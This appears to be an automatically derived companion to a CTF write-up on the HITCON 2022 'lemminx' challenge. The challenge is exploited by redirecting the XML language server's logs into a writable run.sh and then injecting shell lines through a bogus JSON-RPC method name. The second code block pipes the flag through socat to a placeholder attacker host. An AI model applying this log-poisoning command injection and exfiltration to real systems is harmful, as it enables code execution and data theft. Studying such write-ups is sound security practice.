# lemminx

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4C1DF50CB8FEF5A6`
> Repository: perfectblue/ctf-writeups
> Original path: 2022/hitcon-2022/lemminx/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2022/hitcon-2022/lemminx/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2022
**Difficulty:** 

## Description

LemMinx is started for each connection from /home/ctf/.../run.sh, which is writable. We do an initialize call to make LemMinx start writing it's logs to run.sh: Then call a non-existent JSON-RPC endpoint to pollute run.sh with our code: There are several ways to get a newline and an arbitrary string into run.sh, but the above also avoids printing any ( characters, which would trip up the shell. Then we disconnect and connect again to execute /printflag.

## Concept

LemMinx is started for each connection from /home/ctf/.../run.sh, which is writable. We do an initialize call to make LemMinx start writing it's logs to run.sh: Then call a non-existent JSON-RPC endpoint to pollute run.sh with our code: There are several ways to get a newline and an arbitrary string into run.sh, but the above also avoids printing any ( characters, which would trip up the shell. Then we disconnect and connect again to execute /printflag.

## Objective

Reproduce the documented solution for lemminx and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

socat, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
call('initialize', {
    'rootUri': 'file:///tmp',
    'initializationOptions': {
        'settings': {
            'xml': {
                "logs": {
                    "client": True,
                    "file": "/proc/self/cwd/run.sh"
                },
            },
        },
    },
    'capabilities': { # probably not needed, leftover from past experimentation
        'executeCommand': {
            'dynamicRegistration': True,
        },
    },
})
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
call('aaaa\n/printflag | socat - tcp:your.super.secret.public.ip.box.com:1337\n\nbbbb',{})
```

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2022/hitcon-2022/lemminx/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2022/hitcon-2022/lemminx/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
